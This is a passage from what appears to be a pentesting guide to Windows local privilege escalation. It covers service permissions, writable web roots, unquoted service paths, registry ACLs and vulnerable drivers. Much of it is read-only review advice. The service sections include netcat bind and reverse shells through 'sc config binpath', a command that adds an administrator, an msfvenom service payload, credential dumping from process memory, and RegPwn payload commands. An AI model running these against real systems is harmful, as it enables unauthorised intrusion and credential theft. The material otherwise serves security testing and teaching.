Snort 2 can load shared libraries from a `dynamicpreprocessor directory` declared in the configuration selected with `snort.exe -c <config>`. For a scheduled task or service that runs Snort under a different account, inspect that exact configuration and the declared module directory ACL. If your token can create files there, the path is a review candidate for code execution when that task or service next loads modules. Verify the run-as account's effective privileges, the active configuration, module compatibility, and any deny or share restrictions; a writable directory alone does not establish escalation. [Snort's dynamic-preprocessor documentation](https://www.snort.org/documents/dpx-readme) describes runtime module loading.

### Privileged web service with a writable document root

On a Windows Apache installation, compare the service's executable path and run-as account with the `DocumentRoot` in its active `httpd.conf`. For a conventional XAMPP layout, inspect `C:\xampp\apache\conf\httpd.conf` and the ACL on its configured document root, often `C:\xampp\htdocs`. If a lower-privileged user can create files in that root while Apache runs as `LocalSystem`, server-side code execution may cross the host privilege boundary. Confirm the service is running, that the exact path is served, and that a server-side handler processes the file type; a writable root by itself proves only file creation. Inspect ACLs without writing a probe:

```powershell
Get-CimInstance Win32_Service -Filter "Name='Apache2.4'" | Select-Object Name, State, StartName, PathName
Select-String -Path 'C:\xampp\apache\conf\httpd.conf' -Pattern '^\s*DocumentRoot\s+'
icacls 'C:\xampp\htdocs'
```

For a conventional WAMP installation, the service may point to a versioned `C:\wamp64\bin\apache\apache*\bin\httpd.exe` (or `C:\wamp\...` for a 32-bit layout), with configuration beside it under `conf\httpd.conf` and a default `C:\wamp64\www` or `C:\wamp\www` root. Check the exact service image, its run-as identity, the effective `DocumentRoot` (including `${INSTALL_DIR}` expansion and virtual-host overrides), and the root ACL together. A writable WAMP directory does not establish that Apache runs as `SYSTEM` or executes the submitted file. [Apache documents how a Windows service selects its configuration](https://httpd.apache.org/docs/2.4/platform/windows.html#winnt-service).

### Writable IIS root and application-pool network identity

For IIS, map a writable physical directory to an **active site/application** in `applicationHost.config`, then identify its configured pool and server-side handler. Code placed in a served directory runs as the pool only if IIS processes that file type and the route is reachable. Check the current user's effective create-file access, site runtime state, handler and per-path overrides before treating a writable directory as code execution.

ASP.NET dynamic compilation introduces a separate path to review: generated files under the application's compilation directory. The default is a `Temporary ASP.NET Files` directory beneath the relevant .NET Framework installation, but the application's `<compilation tempDirectory>` can change it. [Microsoft documents the location and per-application subdirectories](https://learn.microsoft.com/en-us/previous-versions/aspnet/ms366723%28v%3Dvs.100%29) and [recommends isolating compilation directories when application pools do not trust each other](https://learn.microsoft.com/en-us/iis/manage/creating-websites/provisioning-iis-7-sites-for-shared-hosting#configuring-aspnet-temporary-compilation-directories). If a lower-privileged token can alter generated source in the **specific** application's cache, determine whether that application recompiles it under a more privileged [worker-process identity](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). A file or directory ACL alone does not prove code execution: correlate the cache with the active application, effective token and ACL, compilation settings, process identity, and timing of any recompile. Use read-only metadata review; do not trigger compilation or alter cache files during enumeration.

An IIS pool configured as `ApplicationPoolIdentity` or `NetworkService` commonly authenticates to domain resources as the **host computer account**, even though its local token may be low-privileged. `LocalSystem` is already highly privileged locally and also uses the computer account on the network; `LocalService` normally presents anonymous network credentials. A `SpecificUser` pool uses its configured account instead. [Microsoft documents these identity types](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/applicationpools/add/processmodel) and [the application-pool network identity](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). An omitted identity setting can inherit pool defaults, which differ across IIS generations, so resolve the effective configuration instead of guessing from the pool name. If code execution reaches a pool with computer-account network identity, assess that **specific computer's** directory rights. [DCSync](../active-directory-methodology/dcsync.md) requires replication rights on the domain naming context; a machine-account ticket or host role alone does not prove them. Passive enumeration should inspect configuration and ACLs without uploading a file, making a network authentication, or requesting tickets.

For a readable ASP.NET handler that starts a helper process, trace any request-derived value through authentication, decryption, validation, and command construction. A handler that concatenates a decoded token into `ProcessStartInfo("cmd", "/c ...")` may let shell metacharacters change the command; [Microsoft documents `cmd`'s special characters](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd). Establish that an untrusted caller can actually influence the decoded value and reach the handler, then resolve the effective application-pool or impersonated identity and the child process's identity. A readable source line, a localhost listener, or a token-format weakness alone does not prove privileged command execution. Review source and pool configuration without sending forged requests or running the helper during passive enumeration.

For a PHP service on Windows, a request-controlled path passed to [`include` or `require`](https://www.php.net/manual/en/function.include.php) can evaluate a lower-user-writable PHP file under the worker's identity. Confirm that the request can reach that statement, the resolved path names a file the lower user can modify and the worker can read, applicable PHP path restrictions permit the include, and the worker actually runs with higher privileges. A loopback listener or writable file alone does not establish this chain; inspect the source, service identity, and file ACLs without invoking the endpoint during passive enumeration.

### Memory Password mining

You can create a memory dump of a running process using **procdump** from sysinternals. Services like FTP have the **credentials in clear text in memory**, try to dump the memory and read the credentials.

```bash
procdump.exe -accepteula -ma <proc_name_tasklist>
```

### Insecure GUI apps

**Applications running as SYSTEM may allow an user to spawn a CMD, or browse directories.**

Example: "Windows Help and Support" (Windows + F1), search for "command prompt", click on "Click to open Command Prompt"

### Privileged project-file import

An application that automatically opens projects from a lower-user-writable drop directory crosses an input trust boundary under the importer's account. Review the **exact writable path**, the process or task that opens it, its effective identity, and the parser build. A [historical Ghidra project open/restore issue](https://github.com/NationalSecurityAgency/ghidra/issues/71) allowed XML external entities in project metadata; a network entity on Windows could cause authentication from the importing account if [outbound SMB and NTLM policy](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-ntlm-blocking) permit it. That is a credential-exposure lead, not immediate administrator access: the response must be usable through a separate authorized or vulnerable path, and current builds must be assessed against their actual patch state. Do not open a crafted project during passive enumeration; inspect the import workflow and ACLs.

## Services

The Service Control Manager (SCM) object's [`SC_MANAGER_CREATE_SERVICE` right](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) is separate from rights on an existing service. A successful read-only [`OpenSCManager` access request](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagerw) for that right is a review lead, not proof that a new service can run. [`CreateService` returns a handle](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew) with the service access requested at creation; later reopening the service performs a separate access check and may fail even when the original handle could be used. Verify the effective local or remote token, granted handle rights, service account, start policy, and executable path separately. Do not create or start a service during passive enumeration.

For a remote service-install path, correlate those SCM rights with a share on the target that the **same network logon** can write, its underlying NTFS ACL, and a local executable path that the service account can run. A non-admin account can cross this boundary if unusually broad SCM rights and the file-placement path both exist; an administrative share is not an inherent prerequisite. Share write access alone, or an SCM create-service lead alone, does not establish that the new service can start under a higher identity.

An existing service may invoke a helper executable on startup, shutdown, or another lifecycle event even when that helper is absent from its `ImagePath`. If the helper name is resolved into a lower-user-writable directory and the service runs under a higher identity, a missing helper file is a conditional replacement candidate. Confirm the **actual service code or documented helper invocation**, the resolved executable path and search order, directory creation rights, service identity, and an available lifecycle trigger. A writable service directory or a missing file alone does not establish that the service loads the file; passive review should not start or stop the service.

For an existing service, [`SERVICE_START` permits supplying arguments to `StartService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-startservicew); it is distinct from [`SERVICE_CHANGE_CONFIG`](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights). Review the service's code or documented interface before treating start access as more than a control right. If it uses a caller-selected argument as a log or export path, verify the service identity, exact argument-to-write flow, path restrictions, and the permissions of the **created file**. A write into a protected directory can become escalation only with a separate privileged consumer or loader that accepts that file; a writable log or start right alone is insufficient. Passive inventory should not start the service or create a test file.

For an NSClient++ monitoring agent, a readable `nsclient.ini` is a **configuration review lead**: it may hold web credentials, while `boot.ini` can redirect the configuration to another location. Check the actual service account, WEB listener and access policy, and whether the authenticated role can change settings or scripts. Privileged execution additionally requires `CheckExternalScripts` (or another enabled execution path), an effective right to register or modify a command, and a trigger that runs it under the service identity. A loopback-only listener can still be reachable to a local user, but the file path, password, or listener alone does not establish those rights. Review metadata and permissions without displaying secrets or invoking the web API during passive enumeration. See the [NSClient++ file layout](https://nsclient.org/docs/concepts/file-layout/), [web and script security guidance](https://nsclient.org/docs/setup/securing/), and [external-script configuration](https://nsclient.org/docs/reference/check/CheckExternalScripts/).

For a service whose `ImagePath` is `nssm.exe`, inspect the service's actual run-as account and its `HKLM\SYSTEM\CurrentControlSet\Services\<name>\Parameters\Application` value: [NSSM stores the child application there](https://git.nssm.cc/nssm/nssm/src/96e7f4484a3dc962482c240909fd52b0e0226a60/registry.h), while `AppDirectory` is its configured working directory. Check the child executable and its parent-directory ACLs before treating the wrapper's permissions as the whole service boundary. A local WCF or SOAP endpoint exposed by that child is a separate review lead: confirm the listener is reachable by the lower-privileged user, the exact operation accepts their input, and the service child executes the unsafe operation under a higher identity. The service account, an endpoint URL, or a writable path alone does not prove escalation; avoid invoking service operations during passive enumeration.

For a custom WCF operation, trace a caller-controlled string into any PowerShell runspace. [`Pipeline.Commands.AddScript` adds script text](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.commandcollection.addscript), and [`Pipeline.Invoke` runs the pipeline](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.pipeline.invoke). A [`netTcpBinding` with Windows transport credentials](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/wcf/transport-of-nettcpbinding) authenticates the client, but authorization to call that **specific** operation and the runspace's effective identity must be checked separately. A path from a lower-privileged caller's input to `AddScript` under a higher service identity is a code-execution boundary; a listening port, authenticated client, or unused method in an unrelated assembly alone is not proof. Review the deployed service, contract, authorization, and impersonation settings statically without invoking the endpoint during enumeration.

Service Triggers let Windows start a service when certain conditions occur (named pipe/RPC endpoint activity, ETW events, IP availability, device arrival, GPO refresh, etc.). Even without SERVICE_START rights you can often start privileged services by firing their triggers. See enumeration and activation techniques here:

-
{{#ref}}
service-triggers.md
{{#endref}}

### Visual Studio diagnostic collector service

Visual Studio installations with C/C++ tooling may include `VSStandardCollectorService150`, a diagnostic service configured to run as `LocalSystem`. [CVE-2024-20656](https://www.mdsec.co.uk/2024/01/cve-2024-20656-local-privilege-escalation-in-vsstandardcollectorservice150-service/) used a junction and object-manager-link race to redirect a service DACL reset. The demonstrated escalation also required a usable Visual Studio Setup WMI Provider MSI repair path and its `C:\ProgramData\Microsoft\VisualStudio\SetupWMI\MofCompiler.exe` target. The component was fixed in January 2024.

For passive triage, inspect that one service's account and binary path, check whether the Setup WMI compiler path exists, and verify the installed component's patch status. A service entry, Visual Studio product version, or compiler file alone does not establish that the host is vulnerable. Inspection need not start the service or run a repair.

Get a list of services:

```bash
net start
wmic service list brief
sc query
Get-Service
```

### Permissions

You can use **sc** to get information of a service

```bash
sc qc <service_name>
```

It is recommended to have the binary **accesschk** from _Sysinternals_ to check the required privilege level for each service.

```bash
accesschk.exe -ucqv <Service_Name> #Check rights for different groups
```

It is recommended to check if "Authenticated Users" can modify any service:

```bash
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -uwcqv "BUILTIN\Users" * /accepteula 2>nul
accesschk.exe -uwcqv "Todos" * /accepteula ::Spanish version
```

[You can download accesschk.exe for XP from here](https://github.com/ankh2054/windows-pentest/raw/master/Privelege/accesschk-2003-xp.exe)

### Enable service

If you are having this error (for example with SSDPSRV):

_System error 1058 has occurred._\
_The service cannot be started, either because it is disabled or because it has no enabled devices associated with it._

You can enable it using

```bash
sc config SSDPSRV start= demand
sc config SSDPSRV obj= ".\LocalSystem" password= ""
```

**Take into account that the service upnphost depends on SSDPSRV to work (for XP SP1)**

**Another workaround** of this problem is running:

```
sc.exe config usosvc start= auto
```

### **Modify service binary path**

In the scenario where the "Authenticated users" group possesses **SERVICE_ALL_ACCESS** on a service, modification of the service's executable binary is possible. To modify and execute **sc**:

```bash
sc config <Service_Name> binpath= "C:\nc.exe -nv 127.0.0.1 9988 -e C:\WINDOWS\System32\cmd.exe"
sc config <Service_Name> binpath= "net localgroup administrators username /add"
sc config <Service_Name> binpath= "cmd \c C:\Users\nc.exe 10.10.10.10 4444 -e cmd.exe"

sc config SSDPSRV binpath= "C:\Documents and Settings\PEPE\meter443.exe"
```

### Restart service

```bash
wmic service NAMEOFSERVICE call startservice
net stop [service name] && net start [service name]
```

Privileges can be escalated through various permissions:

- **SERVICE_CHANGE_CONFIG**: Allows reconfiguration of the service binary.
- **WRITE_DAC**: Enables permission reconfiguration, leading to the ability to change service configurations.
- **WRITE_OWNER**: Permits ownership acquisition and permission reconfiguration.
- **GENERIC_WRITE**: Inherits the ability to change service configurations.
- **GENERIC_ALL**: Also inherits the ability to change service configurations.

For the detection and exploitation of this vulnerability, the _exploit/windows/local/service_permissions_ can be utilized.

### Services binaries weak permissions

If a service runs as **`LocalSystem`**, **`LocalService`**, **`NetworkService`**, or a privileged domain account, but **low-privileged users can modify the service EXE or its parent folder**, the service can often be hijacked by **replacing the binary and restarting the service**.

**Check if you can modify the binary that is executed by a service** or if you have **write permissions on the folder** where the binary is located ([**DLL Hijacking**](dll-hijacking/index.html)).\
You can get every binary that is executed by a service using **wmic** (not in system32) and check your permissions using **icacls**:

```bash
for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> %temp%\perm.txt

for /f eol^=^"^ delims^=^" %a in (%temp%\perm.txt) do cmd.exe /c icacls "%a" 2>nul | findstr "(M) (F) :\"
```

You can also use **sc** and **icacls**:

```bash
sc qc <service_name>
icacls "C:\path\to\service.exe"

sc query state= all | findstr "SERVICE_NAME:" >> C:\Temp\Servicenames.txt
FOR /F "tokens=2 delims= " %i in (C:\Temp\Servicenames.txt) DO @echo %i >> C:\Temp\services.txt
FOR /F %i in (C:\Temp\services.txt) DO @sc qc %i | findstr "BINARY_PATH_NAME" >> C:\Temp\path.txt
```

Look for dangerous ACLs granted to **`Everyone`**, **`BUILTIN\Users`**, or **`Authenticated Users`**, especially **`(F)`**, **`(M)`**, or **`(W)`** on the service executable or on the directory containing it. A practical abuse flow is:<sup>[[27]](#references)</sup>

1. Confirm the service account and executable path with `sc qc <service_name>`.
2. Confirm that the binary is writable with `icacls <path>`.
3. Replace the service binary with a payload or a valid malicious service binary.
4. Restart the service with `sc stop <service_name> && sc start <service_name>` (or wait for a reboot / service trigger).

Useful automated checks:<sup>[[28]](#references)</sup>

```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile -Verbose

SharpUp.exe audit ModifiableServiceBinaries
. .\PrivescCheck.ps1
Invoke-PrivescCheck -Extended -Audit
```

> If the service does not allow a normal user to restart it, check whether it starts automatically on boot, has a failure action that relaunches it, or can be triggered indirectly by the application using it.

A writable service EXE may still be locked by its running process. If a **.NET Framework service** has a writable adjacent `<service>.exe.config`, malformed configuration can make the CLR fail on the next restart, releasing the EXE before `Main()` runs. Once the process exits, the binary can be replaced; execution still depends on a subsequent service start. This is an alternative to [AppDomainManager configuration hijacking](dll-hijacking/index.html), which uses the writable config without replacing the EXE. Binary replacement also requires write access to the EXE, and a managed replacement needs a valid config to start.<sup>[[45]](#references)</sup>

### Services registry modify permissions

You should check if you can modify any service registry.\
You can **check** your **permissions** over a service **registry** doing:

```bash
reg query hklm\System\CurrentControlSet\Services /s /v imagepath #Get the binary paths of the services

#Try to write every service with its current content (to check if you have write permissions)
for /f %a in ('reg query hklm\system\currentcontrolset\services') do del %temp%\reg.hiv 2>nul & reg save %a %temp%\reg.hiv 2>nul && reg restore %a %temp%\reg.hiv 2>nul && echo You can modify %a

get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * | findstr /i "<Username> Users Path Everyone"
```

The original permission test was stated as:

It should be checked whether **Authenticated Users** or **NT AUTHORITY\INTERACTIVE** possess `FullControl` permissions. If so, the binary executed by the service can be altered.

Review whether **Authenticated Users** or **NT AUTHORITY\INTERACTIVE** have write-capable registry permissions on a particular service key. An ACL entry alone does not prove effective access: deny entries, the current token, and inherited permissions matter. Registry-key rights are separate from the service object's `SERVICE_CHANGE_CONFIG` and `SERVICE_START` rights. Escalation also requires a usable service configuration field, a way to trigger the service, and a more privileged service identity. See Microsoft's [registry-key rights](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-key-security-and-access-rights) and [service access-rights reference](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights).

To change the Path of the binary executed:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\services\<service_name> /v ImagePath /t REG_EXPAND_SZ /d C:\path\new\binary /f
```

### Registry symlink race to arbitrary HKLM value write (ATConfig)

Some Windows Accessibility features create per-user **ATConfig** keys that are later copied by a **SYSTEM** process into an HKLM session key. A registry **symbolic link race** can redirect that privileged write into **any HKLM path**, giving an arbitrary HKLM **value write** primitive.<sup>[[18]](#references)</sup>

Key locations (example: On-Screen Keyboard `osk`):

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATs` lists installed accessibility features.
- `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATConfig\<feature>` stores user-controlled configuration.
- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\Session<session id>\ATConfig\<feature>` is created during logon/secure-desktop transitions and is writable by the user.

Abuse flow (CVE-2026-24291 / ATConfig):

1. Populate the **HKCU ATConfig** value you want to be written by SYSTEM.
2. Trigger the secure-desktop copy (e.g., **LockWorkstation**), which starts the AT broker flow.
3. **Win the race** by placing an **oplock** on `C:\Program Files\Common Files\microsoft shared\ink\fsdefinitions\oskmenu.xml`; when the oplock fires, replace the **HKLM Session ATConfig** key with a **registry link** to a protected HKLM target.
4. SYSTEM writes the attacker-chosen value to the redirected HKLM path.

Once you have arbitrary HKLM value write, pivot to LPE by overwriting service configuration values:

- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\ImagePath` (EXE/command line)
- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\Parameters\ServiceDll` (DLL)

Pick a service that a normal user can start (e.g., **`msiserver`**) and trigger it after the write. **Note:** the public exploit implementation **locks the workstation** as part of the race.

Example tooling (RegPwn BOF / standalone):<sup>[[19]](#references)</sup>

```bash
beacon> regpwn C:\payload.exe SYSTEM\CurrentControlSet\Services\msiserver ImagePath
beacon> regpwn C:\evil.dll SYSTEM\CurrentControlSet\Services\SomeService\Parameters ServiceDll
net start msiserver
```

### Services registry AppendData/AddSubdirectory permissions

If you have this permission over a registry this means to **you can create sub registries from this one**. In case of Windows services this is **enough to execute arbitrary code:**


{{#ref}}
appenddata-addsubdirectory-permission-over-service-registry.md
{{#endref}}

### Unquoted Service Paths

If the path to an executable is not inside quotes, Windows will try to execute every ending before a space.

For example, for the path `C:\Program Files\Some Folder\Service.exe`, Windows will try to execute:

```bash
C:\Program.exe
C:\Program Files\Some.exe
C:\Program Files\Some Folder\Service.exe
```

List all unquoted service paths, excluding those belonging to built-in Windows services:

```bash
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows" | findstr /i /v '\"'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\system32" | findstr /i /v '\"'  # Not only auto services

# Using PowerUp.ps1
Get-ServiceUnquoted -Verbose
```

```bash
for /f "tokens=2" %%n in ('sc query state^= all^| findstr SERVICE_NAME') do (
	for /f "delims=: tokens=1*" %%r in ('sc qc "%%~n" ^| findstr BINARY_PATH_NAME ^| findstr /i /v /l /c:"c:\windows\system32" ^| findstr /v /c:"\""') do (
		echo %%~s | findstr /r /c:"[a-Z][ ][a-Z]" >nul 2>&1 && (echo %%n && echo %%~s && icacls %%s | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%") && echo.
	)
)
```

```bash
gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | select PathName,DisplayName,Name
```

**You can detect and exploit** this vulnerability with metasploit: `exploit/windows/local/trusted\_service\_path` You can manually create a service binary with metasploit:

```bash
msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

### Recovery Actions

Windows allows users to specify actions to be taken if a service fails. This feature can be configured to point to a binary. If this binary is replaceable, privilege escalation might be possible. More details can be found in the [official documentation](<https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc753662(v=ws.11)?redirectedfrom=MSDN>).

## Scheduled task script targets

For an enabled task that runs `cmd.exe /c` with a `.bat` or `.cmd` file, check the script named in the **action arguments** as well as `cmd.exe`. The same applies to an interpreter's explicit file argument, such as PowerShell `-File`. If a scheduled batch file contains a literal PowerShell `-File` call, inspect that referenced script's ACL too; variables, conditionals, and shell chaining require manual tracing. A caller-writable script or parent directory is a cross-account execution lead only when the configured task principal differs from the caller and the task actually reaches that action. An append-only ACL can matter for scripts, but an earlier `exit` or other control flow may make appended lines unreachable. Confirm effective ACLs, [task execution context](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks), working directory, trigger, and application-control policy before claiming escalation. Inventory should not modify the script or start the task.

## Named streams on accessible files

On NTFS, a readable file can have a named `:$DATA` stream whose contents are not shown by an ordinary directory listing. For a small, relevant set of accessible backups or configuration files, review stream **names and sizes** before opening any content; Windows exposes them through [`FindFirstStreamW` / `FindNextStreamW`](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams), and PowerShell's [`Get-Item -Stream *`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-item). A stream name suggesting a secret is only a lead. Check the file's effective read access, the filesystem's stream support, whether the stream contains usable credentials, and the account they actually authenticate as. Avoid recursive stream scans and printing stream contents during routine enumeration.

## Scheduled Windows Driver Kit helper inputs

The optional Windows Driver Kit includes `StandaloneRunner.exe`, which can consume `command.txt`, `reboot.rsf`, and a project `working\rsf.rsf` file from its run directory. A scheduled task or service that starts this helper with a privileged account can turn low-privilege write access to those inputs into command execution in that account's context, even when the helper executable itself is protected. Confirm the privileged consumer and that **both** sidecar files can be created or modified; finding the helper alone is insufficient.

For a scheduled task, inspect its action's [`WorkingDirectory`](https://learn.microsoft.com/en-us/windows/win32/taskschd/execaction-workingdirectory) and the ACLs of the two sidecar paths. If the task does not specify a working directory, the executable's directory is only a lead to verify, not proof of where the task reads its inputs. The project working-file prerequisite must also be satisfied. Check the actual task principal rather than assuming it runs as SYSTEM.

## Applications

### Installed Applications

Check **permissions of the binaries** (maybe you can overwrite one and escalate privileges) and of the **folders** ([DLL Hijacking](dll-hijacking/index.html)).

```bash
dir /a "C:\Program Files"
dir /a "C:\Program Files (x86)"
reg query HKEY_LOCAL_MACHINE\SOFTWARE

Get-ChildItem 'C:\Program Files', 'C:\Program Files (x86)' | ft Parent,Name,LastWriteTime
Get-ChildItem -path Registry::HKEY_LOCAL_MACHINE\SOFTWARE | ft Name
```

#### Checkmk Windows agent repair path

[CVE-2024-0670](https://checkmk.com/werk/16361) affects older Checkmk Windows agents that wrote command files in `C:\Windows\Temp` and then executed a pre-existing write-protected file when replacement failed. The vendor fixed the issue in 2.1.0p40, 2.2.0p23, 2.3.0b1, and 2.4.0b1. Check the full installed patch level and whether the affected agent operation can run; a branch-only label such as `2.1` cannot establish exposure. Enumeration can inspect version, service state, and Temp permissions without creating files or triggering agent commands.

#### ADSelfService Plus SAML service review

[CVE-2022-47966](https://www.manageengine.com/security/advisory/CVE/cve-2022-47966.html) affected ADSelfService Plus build 6210 and earlier; the vendor fixed it in build 6211. It is relevant only if SAML SSO **is or was** enabled. An installed-product entry or service path is therefore a lead, not a vulnerability verdict: confirm the exact build, the SAML configuration history, network reachability of the service, and the account it runs under. Code execution through the service inherits that account's privileges; SYSTEM execution requires a SYSTEM-run instance. A readable `OfflineBackup_*.ezip` in the product's Backup directory is a separate encrypted backup lead, not evidence of a usable credential or this SAML flaw. Record its path and access rights without unpacking it during routine enumeration.

#### Jenkins controller and domain-account boundaries

On a Windows Jenkins controller, distinguish permission to create or configure a job from permission to start it: [Jenkins documents these as separate `Job/Create`, `Job/Configure`, and `Job/Build` rights](https://www.jenkins.io/doc/book/security/access-control/permissions/). A configured schedule or remote trigger may provide another build route, but confirm that it is enabled and the build actually runs. Execution has the identity of the controller or selected agent, and a stored credential is usable only if the job can access its scope. Separately, inspect access to `JENKINS_HOME` metadata: Jenkins keeps credential material and encryption keys in `credentials.xml`, `secrets/hudson.util.Secret`, and `secrets/master.key` ([Jenkins secret storage](https://www.jenkins.io/doc/developer/security/secrets/)). Their presence alone does not reveal a password; verify **read access to the required files** and a distinct account-reuse path without printing secrets in shared output. If that account has an AD user-object `scriptPath` write right, confirm a writable script path and a real logon or scheduled consumer running as the target user before treating it as cross-user execution. Further group control requires separately verified effective AD rights.

#### Azure Pipelines self-hosted agent identity

For an Azure DevOps Server or Azure Pipelines project, separate permission to **create or edit** a pipeline from permission to **queue** it and use the selected agent pool; [Microsoft documents pipeline permissions](https://learn.microsoft.com/en-us/azure/devops/pipelines/policies/permissions?view=azure-devops) and [pool authorization](https://learn.microsoft.com/en-us/azure/devops/pipelines/agents/pools-queues?view=azure-devops) independently. If a lower-privileged account can submit a script step and run that pipeline on a self-hosted Windows agent, the step executes as the [agent's configured operating-system account](https://learn.microsoft.com/azure/devops/pipelines/agents/agents). Verify the exact pipeline, branch/resource restrictions, authorized pool, runnable job, and agent service identity before claiming a cross-user or SYSTEM transition. An installed agent, project role, or repository write alone is only a lead; review permissions and local service metadata without starting a build during passive enumeration.

#### Microsoft Entra Connect Sync credentials

[Microsoft distinguishes](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions) the **ADSync service account**, which runs the synchronization service and accesses its SQL database, from the **AD DS connector account**, whose directory permissions depend on the configured sync features. Connector credentials are stored encrypted in that database, with key material [protected by DPAPI under the ADSync service account](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/concept-adsync-service-account). An installed sync service, a local administrator-sounding group, or database visibility alone does not establish a decryptable credential or domain escalation. Review the actual database read rights, service-account/key access, installation and SQL layout, configured connector identity, and that identity's effective AD privileges separately. Routine enumeration should show only service and access metadata, not query or print the stored secrets.

#### Printer driver support DLL permissions

An installed printer driver may keep support DLLs under `C:\ProgramData` and load them in a more privileged print process. Review the exact driver directory and DLL ACLs, including parent directories and reparse points, even if printer WMI enumeration is denied. For the [Ricoh printer-driver issue CVE-2019-19363](https://www.ricoh.com/info/2020/0122_1), the reported path was `C:\ProgramData\RICOH_DRV\<driver>\_common\dlz`; [the original disclosure](https://www.pentagrid.ch/de/blog/local-privilege-escalation-in-ricoh-printer-drivers-for-windows-cve-2019-19363/) describes DLL loading by `PrintIsolationHost.exe`. A writable ACL is only a lead: verify effective write access after deny entries, that the relevant driver is installed and loads the file under a privileged identity, and whether the vendor's updated driver or security program has fixed the installation. Do not infer vulnerability from the directory name or driver version alone.

### Write Permissions

Check if you can modify some config file to read some special file or if you can modify some binary that is going to be executed by an Administrator account (schedtasks).

A way to find weak folder/files permissions in the system is doing:

```bash
accesschk.exe /accepteula
# Find all weak folder permissions per drive.
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwdqs "Everyone" c:\
# Find all weak file permissions per drive.
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs "Everyone" c:\*.*
```

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(F) (M) :\" | findstr ":\ everyone authenticated users todos %username%"
icacls ":\Program Files (x86)\*" 2>nul | findstr "(F) (M) C:\" | findstr ":\ everyone authenticated users todos %username%"
```

```bash
Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'Everyone'} } catch {}}

Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'BUILTIN\Users'} } catch {}}
```

### Notepad++ plugin autoload persistence/execution

Notepad++ autoloads any plugin DLL under its `plugins` subfolders. If a writable portable/copy install is present, dropping a malicious plugin gives automatic code execution inside `notepad++.exe` on every launch (including from `DllMain` and plugin callbacks).

{{#ref}}
notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### Run at startup

**Check if you can overwrite some registry or binary that is going to be executed by a different user.**\
**Read** the **following page** to learn more about interesting **autoruns locations to escalate privileges**:


{{#ref}}
privilege-escalation-with-autorun-binaries.md
{{#endref}}

### Drivers

For driver memory-corruption primitives and post-primitive uses, start with the [Windows kernel research index](../../binary-exploitation/windows-kernel-exploitation/README.md). File-operation races and access-check bugs remain linked below.

Look for possible **third party weird/vulnerable** drivers

```bash
driverquery
driverquery.exe /fo table
driverquery /SI
```

If a driver exposes an arbitrary kernel read/write primitive (common in poorly designed IOCTL handlers), you can escalate by stealing a SYSTEM token directly from kernel memory.<sup>[[13]](#references)</sup> See the step‑by‑step technique here:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-rootkits-and-dkom.md
{{#endref}}

{{#ref}}
kernel-mode-file-access-check-bypass.md
{{#endref}}

Related Windows kernel-exploitation material:

For a kernel-mode ring-buffer case with user-writable read/write registers, see the [USB MIDI looped-streaming variant](../../binary-exploitation/array-indexing.md#kernel-driver-variant-usb-midi-looped-streaming).

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-type-confusion-to-npfs-arbitrary-rw.md
{{#endref}}

For race-condition bugs where the vulnerable call opens an attacker-controlled Object Manager path, deliberately slowing the lookup (using max-length components or deep directory chains) can stretch the window from microseconds to tens of microseconds:

{{#ref}}
